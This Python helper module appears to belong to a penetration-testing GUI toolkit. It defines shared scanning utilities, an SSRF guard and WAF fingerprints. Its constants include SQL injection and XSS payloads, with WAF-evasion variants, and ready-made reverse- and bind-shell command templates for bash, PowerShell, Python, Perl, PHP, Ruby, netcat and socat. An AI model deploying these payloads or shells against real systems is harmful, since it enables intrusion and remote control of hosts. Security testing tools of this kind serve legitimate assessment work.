"""Pure-logic helpers used by GUI tool frames.

These functions don't print or prompt - they take inputs and call the provided
``log(msg, tag)`` callback. That makes them trivial to wire into any UI.
"""
from __future__ import annotations

import base64
import hashlib
import html as html_mod
import itertools
import re
import secrets
import socket
import string
import struct
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path
from typing import Callable
from collections.abc import Iterable

Logger = Callable[..., None]  # log(msg, tag=...)

# __all__ must include underscore helpers that sub-modules rely on,
# because wildcard import skips names starting with '_' by default.
__all__ = [
    # stdlib re-exports (sub-modules use these without re-importing)
    "base64", "hashlib", "html_mod", "itertools", "re", "secrets", "socket",
    "string", "struct", "time", "urllib",
    "ThreadPoolExecutor", "as_completed", "Path", "Callable", "Iterable",
    # types
    "Logger",
    # cancellation
    "_stop_check", "set_stop_check", "_should_stop",
    # session
    "_session_lock", "_session",
    "session_get", "session_set", "session_dump", "session_restore",
    # config
    "REQUEST_TIMEOUT", "TLS_VERIFY", "MAX_RETRIES",
    # retry helper
    "_retry",
    # UA
    "UA_POOL", "random_ua",
    # constants
    "COMMON_SERVICES", "COMMON_SUBDOMAINS", "DEFAULT_WEB_PATHS",
    "SECURITY_HEADERS", "HASH_SIGNATURES", "SUPPORTED_HASH_ALGOS",
    "SQL_PAYLOADS", "SQL_ERROR_SIGNATURES",
    "XSS_PAYLOADS_BASIC", "XSS_PAYLOADS_POLYGLOT", "XSS_PAYLOADS_WAF",
    "REVERSE_SHELL_TEMPLATES", "BIND_SHELL_TEMPLATES",
    "MAGIC_SIGNATURES", "USERNAME_SITES", "LEET_MAP",
    "EMAIL_REGEX", "DELIMITER",
    # cache
    "cache_get", "cache_set", "cache_clear",
    "_result_cache", "_cache_lock",
    # authenticated-scan context
    "set_auth_context", "clear_auth_context", "auth_headers", "auth_cookies",
    "auth_status", "merge_auth",
    # shared pooled HTTP session + SSRF guard
    "get_session", "reset_session",
    "SSRF_BLOCKED_NETS", "_host_is_internal", "_ip_blocked",
    # shared WAF/CORS analysis helpers (used by sync + async scanners)
    "WAF_SIGNATURES", "_analyze_cors", "_match_waf",
]

# Module-level cancellation hook (set by TaskRunner before each run).
# Engine functions can call _should_stop() inside long loops.
import threading as _threading

_stop_check: Callable[[], bool] | None = None


def set_stop_check(fn: Callable[[], bool] | None) -> None:
    """Install a callable that returns True when the user requested stop."""
    global _stop_check
    _stop_check = fn


def _should_stop() -> bool:
    """Return True if the user has requested cancellation."""
    return _stop_check() if _stop_check is not None else False


# Cross-tool memory: last scan / discovery results, accessible to "chain" tools.
# Protected by a lock for thread-safe access across concurrent API requests.
_session_lock = _threading.Lock()
_session: dict[str, object] = {
    "last_target": None,
    "last_open_ports": [],
    "last_subdomains": [],
    "last_buster_paths": [],
}


def session_get(key: str, default=None) -> object:
    """Retrieve a value from the cross-tool session memory (thread-safe)."""
    with _session_lock:
        return _session.get(key, default)


def session_set(key: str, value) -> None:
    """Store a value in the cross-tool session memory (thread-safe)."""
    with _session_lock:
        _session[key] = value


def session_dump() -> dict:
    """Snapshot the cross-tool memory (used by the workspace save feature)."""
    import copy
    with _session_lock:
        return copy.deepcopy(_session)


def session_restore(snapshot: dict) -> None:
    """Restore session memory from a previously saved snapshot."""
    if isinstance(snapshot, dict):
        with _session_lock:
            _session.update(snapshot)

# ---------------------------------------------------------------------------
# Global configuration (overridable via environment or programmatically)
# ---------------------------------------------------------------------------
import os as _os

# Default request timeout for HTTP calls (seconds)
REQUEST_TIMEOUT: float = float(_os.environ.get("PENETRATOR_TIMEOUT", "10"))

# TLS certificate verification: True = verify (safe), False = skip (for self-signed targets)
TLS_VERIFY: bool = _os.environ.get("PENETRATOR_TLS_VERIFY", "1") not in ("0", "false", "no")

# Maximum HTTP retry attempts for transient failures
MAX_RETRIES: int = int(_os.environ.get("PENETRATOR_MAX_RETRIES", "2"))


# ---------------------------------------------------------------------------
# Retry helper — exponential backoff for transient HTTP errors
# ---------------------------------------------------------------------------
def _retry(fn, *args, retries: int | None = None, **kwargs):
    """Call *fn* with retry on ConnectionError / Timeout.

    Uses exponential backoff (0.5s, 1s, 2s…).  Returns the first
    successful result or re-raises the last exception.
    """
    max_tries = (retries if retries is not None else MAX_RETRIES) + 1
    import requests as _req
    for attempt in range(max_tries):
        try:
            return fn(*args, **kwargs)
        except (_req.ConnectionError, _req.Timeout):
            if attempt == max_tries - 1:
                raise
            time.sleep(0.5 * (2 ** attempt))


# ---------------------------------------------------------------------------
# User-Agent Rotation (early definition so all functions can use random_ua())
# ---------------------------------------------------------------------------
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/125.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Edg/125.0.0.0",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "curl/8.7.1",
    "python-requests/2.32.0",
    "Wget/1.21.4",
    "PostmanRuntime/7.38.0",
    "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
    "Mozilla/5.0 (iPad; CPU OS 17_5 like Mac OS X) AppleWebKit/605.1.15",
]


def random_ua() -> str:
    """Return a random User-Agent from the pool."""
    return secrets.choice(UA_POOL)


# ---------------------------------------------------------------------------
# Constants (shared with CLI modules)
# ---------------------------------------------------------------------------
COMMON_SERVICES = {
    21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns",
    80: "http", 110: "pop3", 135: "msrpc", 139: "netbios", 143: "imap",
    443: "https", 445: "smb", 465: "smtps", 587: "submission", 993: "imaps",
    995: "pop3s", 1433: "mssql", 1521: "oracle", 3306: "mysql", 3389: "rdp",
    5432: "postgresql", 5900: "vnc", 6379: "redis", 8080: "http-alt",
    8443: "https-alt", 27017: "mongodb",
}

COMMON_SUBDOMAINS = [
    "www", "mail", "ftp", "webmail", "smtp", "pop", "ns1", "ns2", "webdisk",
    "admin", "forum", "blog", "login", "api", "dev", "test", "stage", "m",
    "mobile", "shop", "store", "status", "static", "cdn", "assets", "img",
    "images", "download", "downloads", "docs", "help", "support", "portal",
    "vpn", "remote", "cpanel", "secure", "server", "git", "gitlab", "jenkins",
    "grafana", "kibana", "beta", "demo", "staging", "app", "apps", "intranet",
    "news", "media", "video", "chat", "monitor", "jira", "wiki", "sso",
]

DEFAULT_WEB_PATHS = [
    "admin", "administrator", "login", "wp-admin", "wp-login.php",
    "wp-content", "wp-includes", "config.php", "config.bak", "config.old",
    "backup", "backup.zip", "backup.tar.gz", ".git", ".git/config", ".env",
    ".htaccess", ".htpasswd", "robots.txt", "sitemap.xml", "phpinfo.php",
    "phpmyadmin", "server-status", "test.php", "info.php", "setup.php",
    "install.php", "shell.php", "upload", "uploads", "images", "assets",
    "api", "api/v1", "api/v2", "users", "user", "profile", "dashboard",
    "console", "manage", "panel", "cpanel", "webmail", "mail",
    "backup.sql", "database.sql", "db.sql", "dump.sql",
    "README.md", "LICENSE", "package.json", "composer.json",
    "debug", "phpmyadmin/index.php", "adminer.php",
]

SECURITY_HEADERS = {
    "Strict-Transport-Security": "Enforces HTTPS",
    "Content-Security-Policy": "Restricts resource origins",
    "X-Frame-Options": "Anti-clickjacking",
    "X-Content-Type-Options": "MIME sniffing protection",
    "Referrer-Policy": "Controls Referer header",
    "Permissions-Policy": "Browser feature permissions",
    "X-XSS-Protection": "Legacy XSS filter",
}

HASH_SIGNATURES: list[tuple[str, re.Pattern[str]]] = [
    ("MD5",            re.compile(r"^[a-f0-9]{32}$", re.I)),
    ("SHA-1",          re.compile(r"^[a-f0-9]{40}$", re.I)),
    ("SHA-224",        re.compile(r"^[a-f0-9]{56}$", re.I)),
    ("SHA-256",        re.compile(r"^[a-f0-9]{64}$", re.I)),
    ("SHA-384",        re.compile(r"^[a-f0-9]{96}$", re.I)),
    ("SHA-512",        re.compile(r"^[a-f0-9]{128}$", re.I)),
    ("NTLM",           re.compile(r"^[a-f0-9]{32}$", re.I)),
    ("bcrypt",         re.compile(r"^\$2[abxy]\$\d+\$.{53}$")),
    ("Argon2",         re.compile(r"^\$argon2(id|i|d)\$")),
    ("SHA-512 crypt",  re.compile(r"^\$6\$")),
    ("SHA-256 crypt",  re.compile(r"^\$5\$")),
    ("MD5 crypt",      re.compile(r"^\$1\$")),
    ("MySQL 4.1+",     re.compile(r"^\*[A-F0-9]{40}$")),
]

SUPPORTED_HASH_ALGOS = ("md5", "sha1", "sha224", "sha256", "sha384", "sha512")

SQL_PAYLOADS = [
    "'", "\"", "' OR '1'='1", "' OR '1'='1' -- ", "' OR 1=1-- -",
    "\" OR \"1\"=\"1", "') OR ('1'='1", "' UNION SELECT NULL-- ",
    "admin' -- ",
]
SQL_ERROR_SIGNATURES = [
    "you have an error in your sql syntax", "warning: mysql",
    "unclosed quotation mark", "quoted string not properly terminated",
    "pg_query()", "pg::syntaxerror", "sqlite3::", "ora-00933", "ora-00921",
    "microsoft odbc", "microsoft sql server", "sqlstate", "odbc driver",
]

XSS_PAYLOADS_BASIC = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "<body onload=alert(1)>",
    "<iframe src=\"javascript:alert(1)\">",
    "\"><script>alert(1)</script>",
    "'><script>alert(1)</script>",
    "<details open ontoggle=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
]
XSS_PAYLOADS_POLYGLOT = [
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
    "\"><img src=x onerror=alert(1)>",
    "</script><svg/onload=alert(1)>",
]
XSS_PAYLOADS_WAF = [
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "<ScRipT>alert(1)</sCrIpT>",
    "<img src=x oneonerrorrror=alert(1)>",
    "<math><brute href=javascript:alert(1)>X</brute>",
    "%3Cscript%3Ealert(1)%3C/script%3E",
]

REVERSE_SHELL_TEMPLATES = {
    "Bash":          'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1',
    "PowerShell":    '$c=New-Object System.Net.Sockets.TCPClient("{lhost}",{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$out=(Invoke-Expression $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($out);$s.Write($sb,0,$sb.Length);$s.Flush()}};$c.Close()',
    "Python (nix)":  'import socket,subprocess,os;s=socket.socket();s.connect(("{lhost}",{lport}));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])',
    "Python (win)":  'import socket,subprocess,os;s=socket.socket();s.connect(("{lhost}",{lport}));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["cmd.exe"])',
    "Perl":          'perl -e \'use Socket;$i="{lhost}";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}};\'',
    "PHP":           'php -r \'$sock=fsockopen("{lhost}",{lport});exec("/bin/sh -i <&3 >&3 2>&3");\'',
    "Ruby":          'ruby -rsocket -e\'f=TCPSocket.open("{lhost}",{lport}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)\'',
    "Netcat (mkfifo)": 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f',
    "Socat":         'socat tcp-connect:{lhost}:{lport} exec:bash,pty,stderr,setsid,sigint,sane',
}

BIND_SHELL_TEMPLATES = {
    "nc (Linux)":   'nc -lvp {lport} -e /bin/bash',
    "nc (Windows)": 'nc -lvp {lport} -e cmd.exe',
    "ncat":         'ncat -lvp {lport} -e /bin/bash',
    "Python":       'python -c \'import socket,subprocess,os;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",{lport}));s.listen(1);c,a=s.accept();[os.dup2(c.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])\'',
    "Perl":         'perl -e \'use Socket;$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));setsockopt(S,SOL_SOCKET,SO_REUSEADDR,1);bind(S,sockaddr_in($p,INADDR_ANY));listen(S,5);while(1){{accept(C,S);open(STDIN,">&C");open(STDOUT,">&C");open(STDERR,">&C");exec("/bin/sh -i");}}\'',
}

MAGIC_SIGNATURES: list[tuple[bytes, str]] = [
    (b"\x89PNG\r\n\x1a\n",        "PNG image"),
    (b"\xFF\xD8\xFF",              "JPEG image"),
    (b"GIF87a",                    "GIF image (87a)"),
    (b"GIF89a",                    "GIF image (89a)"),
    (b"BM",                        "BMP image"),
    (b"%PDF",                      "PDF document"),
    (b"PK\x03\x04",                "ZIP / OOXML / JAR"),
    (b"Rar!\x1a\x07\x00",          "RAR v1.5+"),
    (b"Rar!\x1a\x07\x01\x00",      "RAR v5+"),
    (b"\x1f\x8b\x08",              "GZIP"),
    (b"7z\xBC\xAF\x27\x1C",        "7-Zip"),
    (b"MZ",                        "Windows PE executable"),
    (b"\x7FELF",                   "Linux ELF executable"),
    (b"\xCA\xFE\xBA\xBE",          "Java class / Mach-O FAT"),
    (b"\xFE\xED\xFA\xCE",          "Mach-O (32-bit)"),
    (b"\xFE\xED\xFA\xCF",          "Mach-O (64-bit)"),
    (b"SQLite format 3\x00",       "SQLite database"),
    (b"ID3",                       "MP3 (ID3)"),
    (b"OggS",                      "OGG"),
    (b"RIFF",                      "RIFF (WAV/AVI)"),
    (b"fLaC",                      "FLAC audio"),
]

USERNAME_SITES: dict[str, str] = {
    "GitHub":     "https://github.com/{u}",
    "GitLab":     "https://gitlab.com/{u}",
    "Twitter/X":  "https://x.com/{u}",
    "Instagram":  "https://www.instagram.com/{u}/",
    "Reddit":     "https://www.reddit.com/user/{u}",
    "Medium":     "https://medium.com/@{u}",
    "DevTo":      "https://dev.to/{u}",
    "Hashnode":   "https://hashnode.com/@{u}",
    "HackerNews": "https://news.ycombinator.com/user?id={u}",
    "HackerOne":  "https://hackerone.com/{u}",
    "Bugcrowd":   "https://bugcrowd.com/{u}",
    "Twitch":     "https://www.twitch.tv/{u}",
    "YouTube":    "https://www.youtube.com/@{u}",
    "TikTok":     "https://www.tiktok.com/@{u}",
    "Keybase":    "https://keybase.io/{u}",
    "Steam":      "https://steamcommunity.com/id/{u}",
    "StackOverflow": "https://stackoverflow.com/users/{u}",
    "SoundCloud": "https://soundcloud.com/{u}",
    "Vimeo":      "https://vimeo.com/{u}",
    "Pinterest":  "https://www.pinterest.com/{u}/",
}

LEET_MAP = {
    "a": ["a", "A", "4", "@"], "b": ["b", "B", "8"], "e": ["e", "E", "3"],
    "g": ["g", "G", "9"], "i": ["i", "I", "1", "!"], "l": ["l", "L", "1"],
    "o": ["o", "O", "0"], "s": ["s", "S", "5", "$"], "t": ["t", "T", "7"],
    "z": ["z", "Z", "2"],
}

EMAIL_REGEX = re.compile(r"^[A-Za-z0-9._%+-]+@([A-Za-z0-9.-]+\.[A-Za-z]{2,})$")
DELIMITER = "<<<PEN_END>>>"


# ---------------------------------------------------------------------------
# Results cache — memoize recent scan results to avoid redundant HTTP calls
# ---------------------------------------------------------------------------
_CACHE_TTL: float = float(_os.environ.get("PENETRATOR_CACHE_TTL", "300"))
_cache_lock = _threading.Lock()
_result_cache: dict[str, tuple[float, object]] = {}
_CACHE_MAX = 200


def cache_get(key: str):
    """Return cached result if still fresh, else None."""
    with _cache_lock:
        entry = _result_cache.get(key)
        if entry and (time.time() - entry[0]) < _CACHE_TTL:
            return entry[1]
        if entry:
            del _result_cache[key]
    return None


def cache_set(key: str, value) -> None:
    """Store a scan result in cache."""
    with _cache_lock:
        if len(_result_cache) >= _CACHE_MAX:
            oldest = min(_result_cache, key=lambda k: _result_cache[k][0])
            del _result_cache[oldest]
        _result_cache[key] = (time.time(), value)


def cache_clear() -> int:
    """Flush all cached results. Returns count of evicted entries."""
    with _cache_lock:
        n = len(_result_cache)
        _result_cache.clear()
        return n


# ---------------------------------------------------------------------------
# Authenticated-scan context — lets web scanners reach login-gated surfaces
# ---------------------------------------------------------------------------
# Most real applications hide their attack surface behind a login. Scanners
# build requests with only a random UA, so anything authenticated is invisible.
# This module-level context (cookies + headers/bearer) is merged into outgoing
# requests by merge_auth()/auth_cookies() so a single set_auth_context() call
# unlocks the existing checks against authenticated targets.
_auth_lock = _threading.Lock()
_auth_context: dict[str, dict] = {"headers": {}, "cookies": {}}


def set_auth_context(*, headers: dict | None = None,
                     cookies: dict | None = None,
                     bearer: str | None = None) -> None:
    """Install auth material merged into every subsequent scan request.

    *headers*  — arbitrary request headers (e.g. a custom API key header).
    *cookies*  — session cookies (name→value) captured from a logged-in browser.
    *bearer*   — shorthand that sets ``Authorization: Bearer <token>``.
    Any argument left None leaves that part of the context unchanged.
    """
    with _auth_lock:
        if headers is not None:
            _auth_context["headers"] = dict(headers)
        if cookies is not None:
            _auth_context["cookies"] = dict(cookies)
        if bearer is not None:
            _auth_context["headers"] = {**_auth_context["headers"],
                                        "Authorization": f"Bearer {bearer}"}


def clear_auth_context() -> None:
    """Drop all configured auth material (return to anonymous scanning)."""
    with _auth_lock:
        _auth_context["headers"] = {}
        _auth_context["cookies"] = {}


def auth_headers() -> dict:
    """Return a copy of the configured auth headers (empty if none)."""
    with _auth_lock:
        return dict(_auth_context["headers"])


def auth_cookies() -> dict:
    """Return a copy of the configured auth cookies (empty if none)."""
    with _auth_lock:
        return dict(_auth_context["cookies"])


def auth_status() -> dict:
    """Summarize the auth context without leaking secret values."""
    with _auth_lock:
        return {
            "authenticated": bool(_auth_context["headers"] or _auth_context["cookies"]),
            "header_names": sorted(_auth_context["headers"]),
            "cookie_names": sorted(_auth_context["cookies"]),
        }


def merge_auth(headers: dict | None = None) -> dict:
    """Build a request-headers dict: a random UA + caller headers + auth headers.

    Auth headers take precedence so an explicit ``Authorization``/API-key header
    always wins. Use together with ``cookies=auth_cookies() or None``.
    """
    out: dict = {"User-Agent": random_ua()}
    if headers:
        out.update(headers)
    out.update(auth_headers())
    return out


# ---------------------------------------------------------------------------
# Shared connection-pooled HTTP session (keep-alive + retry) for sync scanners
# ---------------------------------------------------------------------------
# Bare requests.get()/post() open a fresh TCP+TLS connection every call; serial
# loops that fetch many same-host resources (e.g. up to 20 linked JS files) pay
# that cost repeatedly. get_session() returns one process-wide pooled Session so
# same-host bursts reuse connections. Auth is applied per-call via merge_auth()/
# auth_cookies() rather than baked into session defaults, to avoid leaking
# cookies across unrelated target hosts.
_http_session = None
_http_session_lock = _threading.Lock()

# SSRF guard for outbound scan HTTP: validates the host of EVERY request the
# pooled session sends — including each redirect hop, because requests re-enters
# the adapter per hop. This closes the "target 302-redirects to 169.254.169.254
# / 127.0.0.1" bypass that a one-time pre-check misses, and re-resolves on each
# hop so a name can't flip to an internal IP mid-chain. Toggle with
# PENETRATOR_SSRF_PROTECTION=0.
_SSRF_PROTECT: bool = _os.environ.get("PENETRATOR_SSRF_PROTECTION", "1") \
    not in ("0", "false", "no")


def _build_ssrf_blocked_nets():
    import ipaddress
    return [
        ipaddress.ip_network(n) for n in (
            "127.0.0.0/8", "10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16",
            "169.254.0.0/16", "0.0.0.0/8", "100.64.0.0/10", "192.0.0.0/24",
            "192.0.2.0/24", "198.18.0.0/15", "198.51.100.0/24",
            "203.0.113.0/24", "240.0.0.0/4", "255.255.255.255/32",
            "::1/128", "::/128", "fc00::/7", "fe80::/10", "::ffff:0:0/96",
            "64:ff9b::/96", "2001:db8::/32",
        )
    ]


SSRF_BLOCKED_NETS = _build_ssrf_blocked_nets()


def _ip_blocked(ip) -> bool:
    """True if an ipaddress object is internal/reserved/non-global."""
    mapped = getattr(ip, "ipv4_mapped", None)
    if mapped is not None:
        ip = mapped
    if any(ip in net for net in SSRF_BLOCKED_NETS):
        return True
    return (not ip.is_global) or ip.is_loopback or ip.is_private \
        or ip.is_link_local or ip.is_reserved or ip.is_multicast \
        or ip.is_unspecified


def _host_is_internal(host: str) -> bool:
    """Resolve *host* and return True if it is (or maps to) an internal IP.

    Fails CLOSED: an unresolvable host is treated as internal/blocked.
    """
    import ipaddress
    if not host:
        return True
    try:
        return _ip_blocked(ipaddress.ip_address(host))
    except ValueError:
        pass
    try:
        resolved = socket.getaddrinfo(host, None, socket.AF_UNSPEC)
        ips = {ipaddress.ip_address(r[4][0]) for r in resolved}
    except (socket.gaierror, OSError, ValueError):
        return True
    if not ips:
        return True
    return any(_ip_blocked(ip) for ip in ips)


def _make_ssrf_adapter(base_cls):
    """Build an HTTPAdapter subclass that blocks internal targets per-request."""
    import requests as _req

    class _SSRFGuardAdapter(base_cls):
        def send(self, request, *args, **kwargs):
            if _SSRF_PROTECT:
                host = urllib.parse.urlparse(request.url).hostname
                if _host_is_internal(host or ""):
                    raise _req.exceptions.ConnectionError(
                        f"SSRF blocked: {host} resolves to an internal/"
                        "reserved address")
            return super().send(request, *args, **kwargs)

    return _SSRFGuardAdapter


def get_session():
    """Return a process-wide connection-pooled ``requests.Session`` with retry
    and per-request (per-redirect-hop) SSRF validation."""
    global _http_session
    import requests as _req
    from requests.adapters import HTTPAdapter
    guard_cls = _make_ssrf_adapter(HTTPAdapter)
    with _http_session_lock:
        if _http_session is None:
            sess = _req.Session()
            try:
                from urllib3.util.retry import Retry
                retry = Retry(
                    total=MAX_RETRIES, connect=MAX_RETRIES, read=MAX_RETRIES,
                    backoff_factor=0.5,
                    status_forcelist=(500, 502, 503, 504),
                    allowed_methods=frozenset(
                        ["GET", "HEAD", "OPTIONS", "POST"]),
                    raise_on_status=False,
                )
                adapter = guard_cls(max_retries=retry,
                                    pool_connections=32, pool_maxsize=64)
            except Exception:
                adapter = guard_cls(pool_connections=32, pool_maxsize=64)
            sess.mount("http://", adapter)
            sess.mount("https://", adapter)
            _http_session = sess
        return _http_session


def reset_session() -> None:
    """Close and drop the shared HTTP session (used by tests / config reload)."""
    global _http_session
    with _http_session_lock:
        if _http_session is not None:
            try:
                _http_session.close()
            except Exception:
                pass
            _http_session = None


# ---------------------------------------------------------------------------
# Shared analysis helpers used by both the sync scanners (web_attacks) and
# their async twins (async_scan). Extracted here so the analysis logic lives
# in exactly one place.
# ---------------------------------------------------------------------------
def _analyze_cors(url_host, origin: str, acao, acac) -> dict:
    """Classify a single CORS probe result.

    Returns ``{"origin","acao","acac","risky","notes"}`` using the shared
    reflected-origin / wildcard / creds-with-non-wildcard rules.
    """
    risky = False
    notes: list[str] = []
    if acao == origin:
        risky = True
        notes.append("reflected origin")
    if acao == "*":
        notes.append("wildcard")
    if acac and acac.lower() == "true" and acao and acao != "*":
        notes.append("creds=true with non-wildcard ACAO")
        risky = True
    return {"origin": origin, "acao": acao, "acac": acac,
            "risky": risky, "notes": notes}


# WAF fingerprint signatures — shared by sync waf_detect and async
# waf_detect_async. name, list of (where, regex); where ∈ header/cookie/body/server.
WAF_SIGNATURES: list[tuple[str, list[tuple[str, str]]]] = [
    ("Cloudflare",        [("header", "cf-ray"), ("server", "cloudflare")]),
    ("AWS WAF",           [("header", "x-amzn-requestid"), ("header", "x-amz-cf-id")]),
    ("Akamai",            [("header", "akamai-"), ("server", "akamai")]),
    ("Imperva Incapsula", [("cookie", "incap_ses"), ("cookie", "visid_incap")]),
    ("Sucuri",            [("server", "sucuri/"), ("header", "x-sucuri-id")]),
    ("F5 BIG-IP",         [("cookie", "bigipserver"), ("cookie", "ts[a-z0-9]+=")]),
    ("Barracuda",         [("cookie", "barra_counter_session"), ("server", "barracuda")]),
    ("ModSecurity",       [("server", "mod_security"), ("body", "mod_security")]),
    ("Wallarm",           [("header", "x-wallarm")]),
    ("StackPath",         [("server", "stackpath")]),
    ("Fastly",            [("header", "fastly-debug-digest"), ("server", "fastly")]),
    ("Azure Front Door",  [("header", "x-azure-ref")]),
    ("Google Cloud Armor",[("server", "google frontend")]),
]


def _match_waf(headers_str: str, cookies_str: str, server: str,
               body: str) -> set:
    """Return the set of WAF names whose signatures match a response.

    ``headers_str`` is a newline-joined ``key: value`` blob (keys lowercased),
    ``cookies_str`` a newline-joined ``name=`` blob, ``server`` the lowercased
    Server header, and ``body`` the (possibly un-lowercased) response body.
    """
    detected: set = set()
    body_lower = body.lower()
    for name, sigs in WAF_SIGNATURES:
        for where, pattern in sigs:
            target = {
                "header": headers_str,
                "cookie": cookies_str,
                "server": server,
                "body": body_lower,
            }.get(where, "")
            if re.search(pattern, target, re.I):
                detected.add(name)
                break
    return detected


